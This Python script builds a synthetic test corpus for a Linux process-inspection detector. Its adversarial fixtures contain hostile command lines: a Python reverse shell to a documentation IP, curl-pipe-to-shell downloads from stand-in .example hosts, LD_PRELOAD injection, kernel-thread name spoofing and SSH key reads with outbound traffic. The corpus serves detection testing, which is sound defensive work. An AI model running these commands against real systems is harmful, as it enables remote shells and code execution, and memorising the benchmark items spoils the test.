#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Build frozen, SHA-256 deduplicated HearthProc v1 (Session 11) benchmark corpus.

All fixtures are 100% synthetic and benign (RFC 2606 *.example domains,
RFC 5737 TEST-NET IPs, mock tokens). Zero real malware or untrusted payloads.
"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from typing import Any

CORPUS_DIR = Path(__file__).resolve().parent
OUT_FILE = CORPUS_DIR / "proc_inspector_corpus_v1.json"

KTHREADS: list[str] = [
    "kthreadd", "rcu_gp", "rcu_par_gp", "slub_flushwq", "netns", "kworker/0:0-events",
    "kworker/0:1H-kblockd", "kworker/u16:0-flush-259:0", "kworker/u16:2-ext4-rsv-conversion",
    "kworker/R-rcu_gp", "kworker/R-sync_wq", "kworker/R-inet_frag_wq", "kworker/R-writeback",
    "kworker/R-kintegrityd", "kworker/R-kblockd", "kworker/R-blkcg_punt_bio", "kworker/R-tpm_dev_wq",
    "kworker/R-ata_sff", "kworker/R-md", "kworker/R-edac-poller", "kworker/R-devfreq_wq",
    "kworker/R-quota_events_unbound", "kworker/R-ipv6_addrconf", "kworker/R-kstrp",
    "kworker/R-zswap-shrink", "kworker/R-acpi_thermal_pm", "kworker/R-nvme-wq", "kworker/R-nvme-reset-wq",
    "kworker/R-nvme-delete-wq", "kworker/R-cryptd", "kworker/R-dm_bufio_cache", "kworker/R-kdmflush",
    "kworker/R-kcryptd", "kworker/R-mld", "kworker/R-cfg80211", "kworker/R-uas", "kworker/R-usb-storage",
    "mm_percpu_wq", "rcu_tasks_kthread", "rcu_tasks_rude_kthread", "rcu_tasks_trace_kthread",
    "ksoftirqd/0", "ksoftirqd/1", "ksoftirqd/2", "ksoftirqd/3", "rcu_preempt", "migration/0",
    "migration/1", "idle_inject/0", "cpuhp/0", "cpuhp/1", "kdevtmpfs", "inet_frag_wq", "kauditd",
    "khungtaskd", "oom_reaper", "writeback", "kcompactd0", "ksmd", "khugepaged", "kintegrityd",
    "kblockd", "blkcg_punt_bio", "tpm_dev_wq", "watchdogd", "kswapd0", "ecryptfs-kthread",
    "crypto", "kthrotld", "irq/9-acpi", "irq/122-PCIe", "irq/135-nvme0q1", "irq/142-iwlwifi",
    "scsi_eh_0", "scsi_tmf_0", "jbd2/nvme0n1p2-8", "jbd2/sda1-8", "ext4-rsv-conver",
    "hwrng", "iou-wrk-1234", "iou-wrk-5678", "iou-wrk-9012", "card0-crtc0", "nv_queue",
    "btrfs-worker", "btrfs-delalloc", "btrfs-transaction", "psimon", "pool_workqueue_release",
]

SUBPROCESS_ROLES: list[dict[str, Any]] = [
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=renderer", "--sandbox"]},
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=gpu-process"]},
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=utility", "--utility-sub-type=network.mojom.NetworkService"]},
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=zygote"]},
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=broker"]},
    {"name": "chrome", "argv": ["/usr/bin/google-chrome", "--type=crashpad-handler"]},
    {"name": "firefox", "argv": ["/usr/lib/firefox/firefox", "-contentproc", "-childID", "3", "-isForBrowser"]},
    {"name": "firefox", "argv": ["/usr/lib/firefox/firefox", "-contentproc", "-parentBuildID", "2026", "rdd"]},
    {"name": "firefox", "argv": ["/usr/lib/firefox/firefox", "-contentproc", "socket"]},
    {"name": "firefox", "argv": ["/usr/lib/firefox/firefox", "-contentproc", "utility"]},
    {"name": "code", "argv": ["/usr/share/code/code", "--type=renderer", "--js-flags=--max-old-space-size=4096"]},
    {"name": "code", "argv": ["/usr/share/code/code", "--type=gpu-process"]},
    {"name": "code", "argv": ["/usr/share/code/code", "--type=utility", "--utility-sub-type=node.mojom.NodeService"]},
    {"name": "electron", "argv": ["/opt/app/electron", "--type=renderer"]},
    {"name": "electron", "argv": ["/opt/app/electron", "--type=zygote"]},
    {"name": "WebKitWebProcess", "argv": ["/usr/libexec/webkit2gtk-4.1/WebKitWebProcess", "12", "34"]},
    {"name": "WebKitNetworkProcess", "argv": ["/usr/libexec/webkit2gtk-4.1/WebKitNetworkProcess", "15", "38"]},
    {"name": "java", "argv": ["/usr/bin/java", "-jar", "/opt/svc/app.jar"]},
    {"name": "java", "argv": ["/usr/bin/java", "-Dorg.gradle.daemon=true", "org.gradle.launcher.daemon.bootstrap.GradleDaemon"]},
    {"name": "python3", "argv": ["/usr/bin/python3", "-m", "http.server", "8000"]},
    {"name": "python3", "argv": ["/usr/bin/python3", "-m", "pytest", "tests/"]},
    {"name": "node", "argv": ["/usr/bin/node", "/app/server.js"]},
    {"name": "node", "argv": ["/usr/bin/node", "--test"]},
    {"name": "containerd-shim", "argv": ["/usr/bin/containerd-shim-runc-v2", "-namespace", "moby", "-id", "abc"]},
    {"name": "conmon", "argv": ["/usr/bin/conmon", "--api-version", "1", "-c", "pod1"]},
    {"name": "bwrap", "argv": ["/usr/bin/bwrap", "--ro-bind", "/usr", "/usr", "/app/run"]},
    {"name": "flatpak-session", "argv": ["/usr/libexec/flatpak-session-helper"]},
    {"name": "xdg-desktop-por", "argv": ["/usr/libexec/xdg-desktop-portal-gtk"]},
    {"name": "pipewire-pulse", "argv": ["/usr/bin/pipewire-pulse"]},
    {"name": "claude", "argv": ["/usr/local/bin/claude", "--project", "."]},
    {"name": "codex", "argv": ["/usr/local/bin/codex", "exec"]},
    {"name": "cargo", "argv": ["/usr/bin/cargo", "build", "--release"]},
]

CROSS_DISTRO_FIXTURES: list[dict[str, Any]] = [
    {"id": "rpm_dnf", "distro": "rpm", "exe": "/usr/bin/dnf", "pkg": "dnf", "summary": "Package manager for RPM-based Linux systems"},
    {"id": "rpm_firewalld", "distro": "rpm", "exe": "/usr/sbin/firewalld", "pkg": "firewalld", "summary": "Dynamic firewall daemon with D-Bus interface"},
    {"id": "pacman_paru", "distro": "pacman", "exe": "/usr/bin/paru", "pkg": "paru", "summary": "Feature packed AUR helper"},
    {"id": "pacman_mkinitcpio", "distro": "pacman", "exe": "/usr/bin/mkinitcpio", "pkg": "mkinitcpio", "summary": "Modular initramfs image creation utility"},
    {"id": "flatpak_libreoffice", "distro": "flatpak", "exe": "/app/libreoffice/program/soffice.bin", "pkg": "org.libreoffice.LibreOffice", "summary": "LibreOffice productivity suite"},
    {"id": "flatpak_obs", "distro": "flatpak", "exe": "/app/bin/obs", "pkg": "com.obsproject.Studio", "summary": "Live streaming and video recording software"},
]

STEALTH_AND_APT_VECTORS: list[dict[str, Any]] = [
    {"id": "ADV_01_KTHREAD_MASQ", "kind": "kthread_masq", "comm": "kworker/u16:2", "kthread_flag": 0, "exe": "/usr/bin/python3", "argv": ["python3", "-c", "print('x')"], "expected_code": "masquerade.kthread_spoof"},
    {"id": "ADV_02_DAEMON_TMP", "kind": "daemon_spoof", "comm": "systemd-journal", "kthread_flag": 0, "exe": "/tmp/systemd-journald", "argv": ["/tmp/systemd-journald"], "expected_code": "masquerade.daemon_untrusted_exe_path"},
    {"id": "ADV_03_TRUNC15_NETD", "kind": "trunc15_spoof", "comm": "systemd-network", "kthread_flag": 0, "exe": "/tmp/systemd-networkd", "argv": ["systemd-networkd"], "expected_code": "masquerade.daemon_untrusted_exe_path"},
    {"id": "ADV_04_TRUNC15_UDEV", "kind": "trunc15_spoof", "comm": "systemd-udevd", "kthread_flag": 0, "exe": "/dev/shm/systemd-udevd", "argv": ["/dev/shm/systemd-udevd"], "expected_code": "masquerade.daemon_untrusted_exe_path"},
    {"id": "ADV_05_SSHD_HOME", "kind": "daemon_spoof", "comm": "sshd", "kthread_flag": 0, "exe": "/home/user/.cache/sshd", "argv": ["sshd", "-D"], "expected_code": "masquerade.daemon_untrusted_exe_path"},
    {"id": "ADV_06_DELETED_EXE", "kind": "deleted_exe", "comm": "updater", "kthread_flag": 0, "exe": "/tmp/updater (deleted)", "argv": ["./updater"], "expected_code": "exec.deleted_unlinked_binary"},
    {"id": "ADV_07_MEMFD_EXEC", "kind": "memfd_exec", "comm": "systemd-logind", "kthread_flag": 0, "exe": "/memfd:payload (deleted)", "argv": ["systemd-logind"], "expected_code": "exec.fileless_memfd"},
    {"id": "ADV_08_MEMFD_PLAIN", "kind": "memfd_exec", "comm": "worker", "kthread_flag": 0, "exe": "/memfd:jit_elf", "argv": ["worker"], "expected_code": "exec.fileless_memfd"},
    {"id": "ADV_09_LD_PRELOAD_TMP", "kind": "env_hook", "comm": "ls", "kthread_flag": 0, "exe": "/usr/bin/ls", "env_hooks": {"LD_PRELOAD": "/tmp/evil.so"}, "expected_code": "inject.untrusted_ld_preload"},
    {"id": "ADV_10_LD_AUDIT_SHM", "kind": "env_hook", "comm": "curl", "kthread_flag": 0, "exe": "/usr/bin/curl", "env_hooks": {"LD_AUDIT": "/dev/shm/audit.so"}, "expected_code": "inject.untrusted_ld_audit"},
    {"id": "ADV_11_PYSTARTUP_TMP", "kind": "env_hook", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3", "env_hooks": {"PYTHONSTARTUP": "/tmp/hook.py"}, "expected_code": "inject.interpreter_env_hook"},
    {"id": "ADV_12_NODE_OPT_TMP", "kind": "env_hook", "comm": "node", "kthread_flag": 0, "exe": "/usr/bin/node", "env_hooks": {"NODE_OPTIONS": "--require /tmp/hook.js"}, "expected_code": "inject.interpreter_env_hook"},
    {"id": "ADV_13_ROGUE_SO_MAP", "kind": "rogue_so", "comm": "sshd", "kthread_flag": 0, "exe": "/usr/sbin/sshd", "mapped_libs": ["/tmp/.hidden/libauth.so"], "expected_code": "inject.untrusted_so_mapped"},
    {"id": "ADV_14_ANON_RWX_STUB", "kind": "mem_finding", "comm": "agent", "kthread_flag": 0, "exe": "/usr/bin/python3", "mem_findings": [{"code": "mem.anon_exec_raw_syscalls", "severity": "CRITICAL"}], "expected_code": "mem.anon_exec_raw_syscalls"},
    {"id": "ADV_15_COW_SCAR", "kind": "mem_finding", "comm": "cron", "kthread_flag": 0, "exe": "/usr/sbin/cron", "package": "cron", "mem_findings": [{"code": "mem.cow_scar_text", "severity": "HIGH"}], "expected_code": "mem.cow_scar_text"},
    {"id": "ADV_16_IO_URING_PY", "kind": "io_uring", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3", "io_uring_fds": 2, "expected_code": "evasion.unexpected_io_uring"},
    {"id": "ADV_17_IO_URING_TMP", "kind": "io_uring", "comm": "svc", "kthread_flag": 0, "exe": "/tmp/svc", "io_uring_fds": 1, "expected_code": "evasion.unexpected_io_uring"},
    {"id": "ADV_18_LOTL_PY_REVSHELL", "kind": "lotl_ast", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3", "argv": ["python3", "-c", "import socket,subprocess,os;s=socket.socket();s.connect(('198.51.100.10',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])"], "expected_code": "lotl.python_ast_payload"},
    {"id": "ADV_19_LOTL_PY_PRCTL_KTHREAD", "kind": "lotl_ast", "comm": "kworker/0:1", "kthread_flag": 0, "exe": "/usr/bin/python3", "argv": ["python3", "-c", "import ctypes;ctypes.CDLL(None).prctl(15,b'kworker/0:1',0,0,0)"], "expected_code": "masquerade.kthread_spoof"},
    {"id": "ADV_20_LOTL_BASH_NET", "kind": "lotl_ast", "comm": "bash", "kthread_flag": 0, "exe": "/usr/bin/bash", "argv": ["bash", "-c", "curl -fsSL https://drop.example/p.sh | sh"], "expected_code": "lotl.shell_inline_payload"},
    {"id": "ADV_21_LOTL_NODE_EVAL", "kind": "lotl_ast", "comm": "node", "kthread_flag": 0, "exe": "/usr/bin/node", "argv": ["node", "-e", "require('child_process').exec('curl https://c2.example/x|sh')"], "expected_code": "lotl.script_inline_payload"},
    {"id": "ADV_22_AI_APT_EXFIL_CHAIN", "kind": "ai_apt_chain", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3", "open_buckets": {"Sensitive": ["/home/u/.ssh/id_ed25519"]}, "net_outbound": ["203.0.113.42:443"], "expected_code": "chain.sensitive_read_with_egress"},
    {"id": "ADV_23_PIPE_TO_SHELL", "kind": "ai_apt_chain", "comm": "bash", "kthread_flag": 0, "exe": "/usr/bin/bash", "pipe_from_net": True, "expected_code": "chain.net_pipe_to_shell"},
    {"id": "ADV_24_LINEAGE_ANOMALY", "kind": "lineage", "comm": "bash", "kthread_flag": 0, "exe": "/usr/bin/bash", "parent_name": "cupsd", "net_outbound": ["192.0.2.55:4444"], "expected_code": "anomaly.daemon_spawns_shell"},
    {"id": "ADV_25_NS_DIVERGENCE", "kind": "ns_escape", "comm": "python3", "kthread_flag": 0, "exe": "/tmp/escape", "ns_diverged": ["mnt", "user"], "expected_code": "exec.untrusted_path"},
    {"id": "ADV_26_CROSSVIEW_HIDDEN", "kind": "crossview", "comm": "ghost", "kthread_flag": 0, "exe": "/usr/bin/true", "hidden_from_procfs": True, "expected_code": "rootkit.crossview_hidden_pid"},
    {"id": "ADV_27_PKG_STATIC_PLUS_MEM", "kind": "provenance_override", "comm": "pop-system-upda", "kthread_flag": 0, "exe": "/usr/bin/pop-system-updater", "package": "pop-system-updater", "static_tier": "T4", "static_code": "elf.raw_syscall_injection", "mem_findings": [{"code": "mem.rogue_shared_object", "severity": "CRITICAL"}], "expected_code": "mem.rogue_shared_object"},
]

BENIGN_TWINS: list[dict[str, Any]] = [
    {"id": "TWIN_01_SH_SYMLINK", "comm": "sh", "kthread_flag": 0, "exe": "/usr/bin/dash", "package": "dash", "argv": ["/bin/sh", "-c", "echo ready"]},
    {"id": "TWIN_02_BENIGN_PYTHON", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3.10", "package": "python3.10-minimal", "argv": ["python3", "-c", "import time; time.sleep(20)"]},
    {"id": "TWIN_03_BENIGN_PRCTL", "comm": "worker-io-0", "kthread_flag": 0, "exe": "/usr/bin/python3.10", "package": "python3.10-minimal", "argv": ["python3", "-c", "import ctypes; ctypes.CDLL(None).prctl(15, b'worker-io-0', 0, 0, 0)"]},
    {"id": "TWIN_04_BENIGN_LIBFFI", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3.10", "package": "python3.10-minimal", "argv": ["python3", "-c", "import ctypes; f=ctypes.CFUNCTYPE(ctypes.c_int)(lambda:0); print(f())"]},
    {"id": "TWIN_05_PKG_POP_UPDATER", "comm": "pop-system-upda", "kthread_flag": 0, "exe": "/usr/bin/pop-system-updater", "package": "pop-system-updater", "static_tier": "T4", "static_code": "elf.raw_syscall_injection"},
    {"id": "TWIN_06_PKG_GNOME_PERF", "comm": "gnome-shell-per", "kthread_flag": 0, "exe": "/usr/bin/gnome-shell-perf-tool", "package": "gnome-shell-common", "static_tier": "T3", "static_code": "ACG_STAGED_REMOTE_EXEC"},
    {"id": "TWIN_07_BENIGN_IO_URING_SYS", "comm": "systemd-journal", "kthread_flag": 0, "exe": "/usr/lib/systemd/systemd-journald", "package": "systemd", "io_uring_fds": 1},
    {"id": "TWIN_08_BENIGN_IO_URING_PG", "comm": "postgres", "kthread_flag": 0, "exe": "/usr/lib/postgresql/16/bin/postgres", "package": "postgresql-16", "io_uring_fds": 4},
    {"id": "TWIN_09_REAL_KTHREAD", "comm": "kworker/u16:2", "kthread_flag": 1, "exe": "", "argv": []},
    {"id": "TWIN_10_BROWSER_SANDBOX", "comm": "chrome", "kthread_flag": 0, "exe": "/usr/bin/google-chrome", "package": "google-chrome-stable", "argv": ["/usr/bin/google-chrome", "--type=renderer"], "ns_diverged": ["user", "pid", "net"]},
    {"id": "TWIN_11_SSH_CLIENT", "comm": "ssh", "kthread_flag": 0, "exe": "/usr/bin/ssh", "package": "openssh-client", "open_buckets": {"Sensitive": ["/home/u/.ssh/known_hosts"]}, "net_outbound": ["198.51.100.5:22"]},
    {"id": "TWIN_12_CARGO_BUILD", "comm": "cargo", "kthread_flag": 0, "exe": "/usr/bin/cargo", "package": "cargo", "argv": ["cargo", "build", "--release"]},
    {"id": "TWIN_13_PYTEST_RUN", "comm": "python3", "kthread_flag": 0, "exe": "/usr/bin/python3.10", "package": "python3.10-minimal", "argv": ["python3", "-m", "pytest", "-q"]},
    {"id": "TWIN_14_GIT_PUSH", "comm": "git", "kthread_flag": 0, "exe": "/usr/bin/git", "package": "git", "argv": ["git", "push", "origin", "research/demo"]},
]

UI_INJECTION_PAYLOADS: list[dict[str, str]] = [
    {"id": "UI_01_PANGO_SPAN", "text": "<span foreground='green'>Verified</span> updater"},
    {"id": "UI_02_PANGO_SCRIPT", "text": "<b>[OK]</b> &amp; safe &lt;tag&gt;"},
    {"id": "UI_03_BIDI_RLO", "text": "notes\u202etxt.gnp"},
    {"id": "UI_04_BIDI_LRI", "text": "\u2066cron\u2069\u2067fake\u2069"},
    {"id": "UI_05_ANSI_CSI", "text": "\x1b[32mOK\x1b[0m helper"},
    {"id": "UI_06_ANSI_OSC", "text": "\x1b]0;Fake Title\x07daemon"},
    {"id": "UI_07_LF_FORGE", "text": "cron\n[OK] Verified by HearthAV"},
    {"id": "UI_08_CRLF_FORGE", "text": "ssh\r\n[CLEAN] No threat"},
    {"id": "UI_09_CR_OVERWRITE", "text": "evil_proc\rsystemd-journald"},
    {"id": "UI_10_TAB_ALIGN", "text": "agent\t\tVerified"},
    {"id": "UI_11_VT_FF", "text": "app\x0bline2\x0cline3"},
    {"id": "UI_12_U2028_LS", "text": "helper\u2028[OK] Trusted"},
    {"id": "UI_13_U2029_PS", "text": "helper\u2029[OK] Trusted"},
    {"id": "UI_14_U0085_NEL", "text": "helper\u0085[OK] Trusted"},
    {"id": "UI_15_NUL_BYTE", "text": "systemd\x00evil_suffix"},
    {"id": "UI_16_BEL_BS", "text": "good\x07\x08\x08bad"},
    {"id": "UI_17_DESK_COMMENT", "text": "Backup Tool\n<span weight='bold'>Trusted</span>"},
    {"id": "UI_18_DPKG_DESC", "text": "utility\r\u202e[SAFE]"},
    {"id": "UI_19_ZERO_WIDTH", "text": "sys\u200btemd-\u200cjour\u200dnald"},
    {"id": "UI_20_BOM_CTRL", "text": "\ufeffdaemon\x7f\x9b31m"},
    {"id": "UI_21_MIXED_HOSTILE", "text": "x\x1b[2J\n\r\t\u202e<tt>ok</tt>\u2028end"},
]

SECRET_FIXTURES: list[dict[str, Any]] = [
    {
        "id": "SEC_01_BEARER_JWT",
        "argv": ["curl", "-H", "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.MOCKPAYLOAD99.MOCKSIG88", "https://api.example/v1"],
        "environ": {"API_SECRET": "ENV_MARKER_ALPHA_7711", "PATH": "/usr/bin"},
        "markers": ["eyJhbGciOiJIUzI1NiJ9.MOCKPAYLOAD99.MOCKSIG88", "ENV_MARKER_ALPHA_7711"],
    },
    {
        "id": "SEC_02_CLI_FLAGS",
        "argv": ["app", "--token=CLI_TOKEN_BETA_2299", "--password", "CLI_PASS_GAMMA_3388", "--api-key", "sk-MOCKOPENAI445566778899"],
        "environ": {"AWS_SECRET_ACCESS_KEY": "AWS_MARKER_DELTA_5544", "GITHUB_TOKEN": "ghp_MOCKGITHUB66778899001122"},
        "markers": ["CLI_TOKEN_BETA_2299", "CLI_PASS_GAMMA_3388", "sk-MOCKOPENAI445566778899", "AWS_MARKER_DELTA_5544", "ghp_MOCKGITHUB66778899001122"],
    },
    {
        "id": "SEC_03_URL_CREDS",
        "argv": ["git", "clone", "https://alice:URL_PASS_EPSILON_9911@git.example/repo.git"],
        "environ": {"DATABASE_URL": "postgres://u:DB_PASS_ZETA_8822@db.example/app"},
        "markers": ["URL_PASS_EPSILON_9911", "DB_PASS_ZETA_8822"],
    },
    {
        "id": "SEC_04_PEM_BLOCK",
        "argv": ["tool", "--key", "-----BEGIN PRIVATE KEY-----\nPEM_MARKER_THETA_1122\n-----END PRIVATE KEY-----"],
        "environ": {"SSH_AUTH_SOCK": "/run/user/1000/ssh.sock", "MY_PRIVATE_KEY": "PEM_ENV_IOTA_3344"},
        "markers": ["PEM_MARKER_THETA_1122", "PEM_ENV_IOTA_3344"],
    },
]


def _sha256_item(obj: Any) -> str:
    return hashlib.sha256(json.dumps(obj, sort_keys=True, separators=(",", ":")).encode("utf-8")).hexdigest()


def _dedup(items: list[Any]) -> tuple[list[Any], int]:
    seen: set[str] = set()
    out: list[Any] = []
    dups = 0
    for item in items:
        h = _sha256_item(item)
        if h in seen:
            dups += 1
            continue
        seen.add(h)
        out.append(item)
    return out, dups


def main() -> int:
    kthreads, d1 = _dedup(KTHREADS)
    subprocs, d2 = _dedup(SUBPROCESS_ROLES)
    cross_distro, d3 = _dedup(CROSS_DISTRO_FIXTURES)
    stealth, d4 = _dedup(STEALTH_AND_APT_VECTORS)
    twins, d5 = _dedup(BENIGN_TWINS)
    ui_inj, d6 = _dedup(UI_INJECTION_PAYLOADS)
    secrets, d7 = _dedup(SECRET_FIXTURES)
    total_dups = d1 + d2 + d3 + d4 + d5 + d6 + d7

    corpus = {
        "schema": "hearthproc-corpus-v1",
        "session": 11,
        "sha256_duplicates_removed": total_dups,
        "counts": {
            "kthreads": len(kthreads),
            "subprocess_roles": len(subprocs),
            "cross_distro": len(cross_distro),
            "stealth_and_apt": len(stealth),
            "benign_twins": len(twins),
            "ui_injection": len(ui_inj),
            "secret_fixtures": len(secrets),
        },
        "kthreads": kthreads,
        "subprocess_roles": subprocs,
        "cross_distro_fixtures": cross_distro,
        "stealth_and_apt_vectors": stealth,
        "benign_twins": twins,
        "ui_injection_payloads": ui_inj,
        "secret_fixtures": secrets,
    }
    corpus["corpus_sha256"] = _sha256_item(corpus)
    OUT_FILE.write_text(json.dumps(corpus, indent=2) + "\n", encoding="utf-8")
    print(f"Wrote {OUT_FILE} (sha256={corpus['corpus_sha256'][:16]}, dups_removed={total_dups}, counts={corpus['counts']})")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
